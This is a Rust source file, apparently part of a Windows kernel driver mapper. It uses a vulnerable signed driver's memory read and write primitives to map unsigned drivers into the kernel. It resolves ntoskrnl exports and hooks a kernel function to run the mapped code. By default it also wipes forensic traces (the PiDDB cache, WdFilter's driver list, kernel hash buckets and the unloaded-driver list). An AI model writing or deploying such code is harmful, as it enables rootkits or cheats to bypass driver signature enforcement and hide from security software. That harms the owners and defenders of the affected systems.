pub mod cr3;
pub mod module;
pub mod err;
pub mod execute;
pub mod cache;

use std::ffi::CString;
use std::io::Error;
use std::ptr;
use goblin::pe::PE;
use libloading::{Library, Symbol};
use peload_rs::backend::LoaderBackend;
use peload_rs::err::LdrError;
use peload_rs::execute::MfsRegister;
use peload_rs::hashbrown::HashMap;
use peload_rs::Ldr;
pub use peload_rs::memory::MemoryProtect;
use peload_rs::memory::module::ModuleLoaded;
use peload_rs::option::{GetExportMethod, LdrOption, UseLoadedModule};
use windows_sys::Win32::Foundation::FreeLibrary;
use windows_sys::Win32::System::LibraryLoader::{LoadLibraryExA, DONT_RESOLVE_DLL_REFERENCES, GetModuleFileNameA};
use winkernl_rs::sys::{PAGE_EXECUTE_READWRITE, PAGE_READWRITE};
use x86_64::{PhysAddr, VirtAddr};
use crate::driver::DeviceDriver;
use crate::DriverMap;
use err::MapErr;
use module::get_all_modules;
use crate::mapper::execute::{ExecuteMode, DLL_HOOK, FUNC_HOOK_NAME};
use crate::mapper::module::{get_module_from_modules, SystemModule, get_module};

pub enum PrimitiveType {
    Physical,
    Virtual,
}

#[derive(Clone)]
pub struct FuncHook {
    pub victim_func: VirtAddr,
    pub original_bytes: Vec<u8>,
    pub target_func: VirtAddr,
}

#[derive(Clone, Copy)]
pub enum AllocType {
    Pool,
    Contiguous,
}

pub struct CustomAlloc<'a, T: DriverMap> {
    pub alloc: &'a dyn Fn(&mut T, MemoryProtect) -> Result<u64, T::E>,
    pub free: &'a dyn Fn(&mut T, u64) -> Result<(), T::E>,
}

pub enum AllocMode<'a, T: DriverMap> {
    Default(AllocType),
    Custom(CustomAlloc<'a, T>),
}

pub struct DrvOption<'a, T: DriverMap> {
    pub execute_mode: ExecuteMode<'a, T>,
    pub alloc_mode: AllocMode<'a, T>,
    pub free_on_drop: bool,
    pub clear_kbucket: bool,
    pub clear_mmunloaded_driver: bool,
    pub clear_wdfilter: bool,
    pub clear_piddb: bool,
}


impl<'a, T: DriverMap> Default for DrvOption<'a, T> {
    fn default() -> Self {
        Self {
            execute_mode: ExecuteMode::default(),
            alloc_mode: AllocMode::Default(AllocType::Contiguous),
            free_on_drop: true,
            clear_kbucket: true,
            clear_mmunloaded_driver: true,
            clear_piddb: true,
            clear_wdfilter: true,
        }
    }
}

pub struct VulnDriverMap<'a, T: DriverMap> {
    driver_path: String,
    driver: &'a DeviceDriver,
    mapper: T,
    loaded: Vec<SystemModule>,
    alloc_pool: VirtAddr,
    alloc_contiguous: VirtAddr,
    free_func: VirtAddr,
    free_pool: VirtAddr,
    rtl_lookup_elm_table_avl: VirtAddr,
    rtl_delete_elm_avl: VirtAddr,
    ex_acquire_resource_exclusive_lite: VirtAddr,
    ex_release_resource_lite: VirtAddr,
    func_hooked: *mut u8,
    _lib_hook: Library,
    cr3: Option<PhysAddr>,
    option: DrvOption<'a, T>,
}

fn nt_path_to_win32(path: &str) -> String {
    if let Some(rest) = path.strip_prefix(r"\SystemRoot") {
        return format!(r"{}{}", std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into()), rest);
    }
    if let Some(rest) = path.strip_prefix(r"\??\") {
        return rest.to_string();
    }
    path.to_string()
}



pub struct LdrDriver<'a, T: DriverMap> {
    ldr: Ldr<VulnDriverMap<'a, T>>,
}

impl<'a, T: DriverMap> LdrDriver<'a, T> {
    pub fn call_entry_point(&mut self) -> Result<i32, MapErr<T::E>> {
        let entry = self.ldr.entry_point();
        let ntstatus = self.ldr.mapper_mut().execute(entry, HashMap::new())?;
        Ok(ntstatus)
    }
}


impl<'a, T: DriverMap> VulnDriverMap<'a, T> {
    pub fn cr3(&self) -> Option<PhysAddr> {
        self.cr3
    }

    fn raw_read_memory(&mut self, addr: u64, buf: &mut [u8]) -> Result<(), T::E> {
        self.mapper.read_memory(self.driver, addr, buf)
    }

    fn raw_write_memory(&mut self, addr: u64, buf: &[u8]) -> Result<(), T::E> {
        self.mapper.write_memory(self.driver, addr, buf)
    }

    pub fn vuln_read_memory(&mut self, va: VirtAddr, buf: &mut [u8]) -> Result<(), MapErr<T::E>> {
        match self.cr3 {
            Some(cr3) => {
                let phys = self.drv_virtual_to_physical(cr3, va)?;
                self.raw_read_memory(phys.as_u64(), buf).map_err(MapErr::ReadError)
            }
            None => self.raw_read_memory(va.as_u64(), buf).map_err(MapErr::ReadError)
        }
    }

    pub fn vuln_write_memory(&mut self, va: VirtAddr, buf: &[u8]) -> Result<(), MapErr<T::E>> {
        match self.cr3 {
            Some(cr3) => {
                let phys = self.drv_virtual_to_physical(cr3, va)?;
                self.raw_write_memory(phys.as_u64(), buf).map_err(MapErr::WriteError)
            }
            None => self.raw_write_memory(va.as_u64(), buf).map_err(MapErr::WriteError)
        }
    }

    pub fn get_func_addr_from_pe(module: &SystemModule, pe: &PE, func_name: &str) -> Result<VirtAddr, MapErr<T::E>> {
        let exported = pe.exports.iter().find(|e| e.name.map(|p| p == func_name).unwrap_or(false)).ok_or(MapErr::ExportNotFound(func_name.into()))?;
        Ok(VirtAddr::new(exported.rva as u64 + module.img_base))
    }
    
    pub fn get_func_addr(&self, module: &str, module_path: &str, func_name: &str) -> Result<VirtAddr, MapErr<T::E>> {
        let module = get_module_from_modules(module, &self.loaded).map_err(MapErr::ModuleNotFound)?;
        let file = std::fs::read(module_path).map_err(MapErr::ReadFileError)?;
        let pe = PE::parse(&file).map_err(MapErr::ParsePeError)?;
        Self::get_func_addr_from_pe(&module, &pe, func_name)
    }


    pub fn new(mapper: T, driver_path: String, driver: &'a DeviceDriver, option: DrvOption<'a, T>) -> Result<Self, MapErr<T::E>> where <T as DriverMap>::E: std::fmt::Debug {
        let lib_hook = unsafe {Library::new(DLL_HOOK).map_err(MapErr::ModuleLoadError)?};
        let func_hooked: Symbol<fn()> = unsafe {lib_hook.get(FUNC_HOOK_NAME).map_err(|_|MapErr::SymbolNotFound(FUNC_HOOK_NAME.into()))?};
        let func_hooked = unsafe {func_hooked.try_as_raw_ptr().map(|p|p as _).unwrap_or(ptr::null_mut())};
        let loaded = get_all_modules().map_err(MapErr::ModuleNotFound)?;
        const MODULE_NAME: &str = "ntoskrnl.exe";
        const MODULE_PATH: &str = r"C:\Windows\System32\ntoskrnl.exe";
        let ntmodule = get_module(MODULE_NAME).map_err(MapErr::ModuleNotFound)?;
        
        let nt_bytes = std::fs::read(MODULE_PATH).map_err(MapErr::ReadFileError)?;
        let nt_pe = PE::parse(&nt_bytes).map_err(MapErr::ParsePeError)?;

        let mut free_func = VirtAddr::zero();
        if let AllocMode::Default(allc_type) = option.alloc_mode {
            let free = match allc_type {
                AllocType::Pool => "ExFreePool",
                AllocType::Contiguous => "MmFreeContiguousMemory"
            };
            free_func = Self::get_func_addr_from_pe(&ntmodule, &nt_pe, free)?;
        }
        let alloc_pool = Self::get_func_addr_from_pe(&ntmodule, &nt_pe, "ExAllocatePool")?;
        let alloc_contiguous_node = Self::get_func_addr_from_pe(&ntmodule, &nt_pe, "MmAllocateContiguousMemory")?;
        let rtl_lookup_elm_table_avl = Self::get_func_addr_from_pe(&ntmodule, &nt_pe, "RtlLookupElementGenericTableAvl")?;
        let rtl_delete_elm_avl = Self::get_func_addr_from_pe(&ntmodule, &nt_pe, "RtlDeleteElementGenericTableAvl")?;
        let ex_acquire_resource_exclusive_lite = Self::get_func_addr_from_pe(&ntmodule, &nt_pe, "ExAcquireResourceExclusiveLite")?;
        let ex_release_resource_lite = Self::get_func_addr_from_pe(&ntmodule, &nt_pe, "ExReleaseResourceLite")?;
        let free_pool = Self::get_func_addr_from_pe(&ntmodule, &nt_pe, "ExFreePool")?;
        #[cfg(feature = "logs")]
        {
            log::debug!("Resolved kernel exports:");
            log::debug!("ExAllocatePool                  ={:#x}", alloc_pool);
            log::debug!("MmAllocateContiguousMemory      = {:#x}", alloc_contiguous_node);
            log::debug!("RtlLookupElementGenericTableAvl = {:#x}", rtl_lookup_elm_table_avl);
            log::debug!("RtlDeleteElementGenericTableAvl = {:#x}", rtl_delete_elm_avl);
            log::debug!("ExAcquireResourceExclusiveLite  = {:#x}", ex_acquire_resource_exclusive_lite);
            log::debug!("ExReleaseResourceLite           = {:#x}", ex_release_resource_lite);
            log::debug!("ExFreePool                      = {:#x}", free_pool);
        }
        let mut this = Self {
            driver, mapper, driver_path,
            cr3: None,
            loaded,
            func_hooked,
            _lib_hook: lib_hook,
            alloc_pool,
            alloc_contiguous: alloc_contiguous_node,
            free_func,
            rtl_lookup_elm_table_avl,
            rtl_delete_elm_avl,
            ex_acquire_resource_exclusive_lite,
            ex_release_resource_lite,
            free_pool,
            option,
        };
        match this.mapper.type_of_primitive() {
            PrimitiveType::Virtual => {},
            PrimitiveType::Physical => this.find_system_cr3_low_stub()?,
        }
        if this.option.clear_piddb {
            this.clear_piddb_cache()?;
        }
        if this.option.clear_wdfilter {
            this.clear_wdfilter_driver()?;
        }
        if this.option.clear_kbucket {
            this.clear_kernel_buckets()?;
        }
        if this.option.clear_mmunloaded_driver {
            this.clear_mm_unload_driver()?;
        }
       Ok(this)
    }

    pub fn get_loaded_modules(&self) -> Result<Vec<ModuleLoaded>, MapErr<T::E>> {
        Ok(self.loaded.iter().map(|m|ModuleLoaded::new(m.filename.clone(), nt_path_to_win32(&m.fullpath), m.img_base, m.size)).collect())
    }

    pub fn map_unsigned_driver(self, bytes: Vec<u8>) -> Result<LdrDriver<'a, T>, LdrError<MapErr<T::E>>> {
        let mut option = LdrOption::default();
        let fn_loaded_module = |this: &mut Self | this.get_loaded_modules();
        option.use_loaded_module = Some(UseLoadedModule::new(false, true, &fn_loaded_module, GetExportMethod::ParseExport));
        option.execute_tls_callback = false;
        option.erase_pe_header = false;
        option.load_module = None;
        option.free_on_drop = self.option.free_on_drop;
        let ldr = Ldr::new_from_pe_bytes(self, bytes, None, None, &option)?;
        Ok(LdrDriver { ldr })
    }
}


impl<'a, T: DriverMap> Drop for VulnDriverMap<'a, T> {
    fn drop(&mut self) {
        let mut hook = None;
        if let ExecuteMode::Default(hf) = &mut self.option.execute_mode {
            hook = hf.take();
        }
        if let Some(hook) = hook.take() {
            match self.vuln_write_memory(hook.victim_func, &hook.original_bytes) {
                Ok(()) => {},
                Err(_) => panic!("failed to write memory : {:#x} - {:#x?}", hook.victim_func, hook.original_bytes),
            }
        }
    }
}


pub fn protect_to_cprotect(protect: MemoryProtect) -> u32 {
    if protect.is_execute() {
        PAGE_EXECUTE_READWRITE
    } else {
        PAGE_READWRITE
    }
}


impl<'a, T: DriverMap> LoaderBackend for VulnDriverMap<'a, T> {
    type E = MapErr<T::E>;
    fn read_memory(&mut self, addr: u64, buf: &mut [u8]) -> Result<(), Self::E> {
        self.vuln_read_memory(VirtAddr::new(addr), buf)
    }

    fn write_memory(&mut self, addr: u64, buf: &[u8]) -> Result<(), Self::E> {
        self.vuln_write_memory(VirtAddr::new(addr), buf)
    }

    fn alloc(&mut self, size: usize, protect: MemoryProtect) -> Result<u64, Self::E> {
        let base = self.alloc_memory(size, protect)?;
        #[cfg(feature = "logs")]
        log::debug!("Allocated {:#x} bytes at {:#x} with protection {:?}",size, base, protect);
        Ok(base)
    }

    fn free(&mut self, addr: u64, _size: usize) -> Result<(), Self::E> {
        #[cfg(feature = "logs")]
        log::debug!("Releasing {:#x} bytes at {:#x}", _size, addr);
        self.free_memory(addr)
    }

    fn resolve_sys_path(&mut self, dll_name: &str) -> Result<String, Self::E> {
        let dll_name = CString::new(dll_name).unwrap();
        unsafe {
            let module = LoadLibraryExA(dll_name.as_ptr() as _, ptr::null_mut(), DONT_RESOLVE_DLL_REFERENCES);
            if module.is_null() {
                return Err(MapErr::RawModuleLoadError(Error::last_os_error()));
            }
            let mut buffer = vec![0u8; 260];
            let len = GetModuleFileNameA(module, buffer.as_mut_ptr(), buffer.len() as u32);
            let result = if len == 0 {
                Err(MapErr::FileNameError(Error::last_os_error()))
            } else {
                buffer.truncate(len as usize);
                Ok(String::from_utf8_lossy(&buffer).into_owned())
            };
            FreeLibrary(module);
            result
        }
    }

    fn read_file(&mut self, path: &str) -> Result<Vec<u8>, Self::E> {
        std::fs::read(path).map_err(MapErr::ReadFileError)
    }

    fn execute(&mut self, addr: u64, arg: HashMap<MfsRegister, u64>) -> Result<i32, Self::E> {
        let rcx = arg.get(&MfsRegister::Rcx).cloned().unwrap_or_default();
        let rdx = arg.get(&MfsRegister::Rdx).cloned().unwrap_or_default();
        let r8 = arg.get(&MfsRegister::R8).cloned().unwrap_or_default();
        let r9 = arg.get(&MfsRegister::R9).cloned().unwrap_or_default();
        self.call_function(VirtAddr::new(addr), rcx, rdx, r8, r9).map(|r|r as i32)
    }
}